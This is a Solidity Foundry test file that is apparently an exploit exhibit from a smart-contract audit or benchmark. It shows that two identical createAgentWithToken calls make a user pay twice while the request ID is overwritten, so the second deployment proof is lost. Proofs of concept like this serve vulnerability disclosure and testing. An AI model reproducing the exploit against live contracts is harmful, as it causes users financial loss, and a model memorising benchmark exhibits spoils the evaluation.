// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_victim_mistake", 1);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        _setupPayment();
        mockToken.mint(user, 200e18);

        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "https://a", address(mockToken)
        );
        vm.stopPrank();

        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                projectId,
                "proposal",
                workerAddress,
                "https://b",
                address(mockToken)
            )
        );
        assertTrue(ok, "second request reverted; no overwrite");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req2, req1, "requestID not overwritten");
        assertEq(mockToken.balanceOf(user), 0, "user did not pay twice");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, req1, "proof1");

        vm.prank(workerAddress);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSignature(
                "submitProofOfDeployment(bytes32,bytes32,string)", projectId, req2, "proof2"
            )
        );
        assertFalse(ok2, "second request was not lost");
    }
}
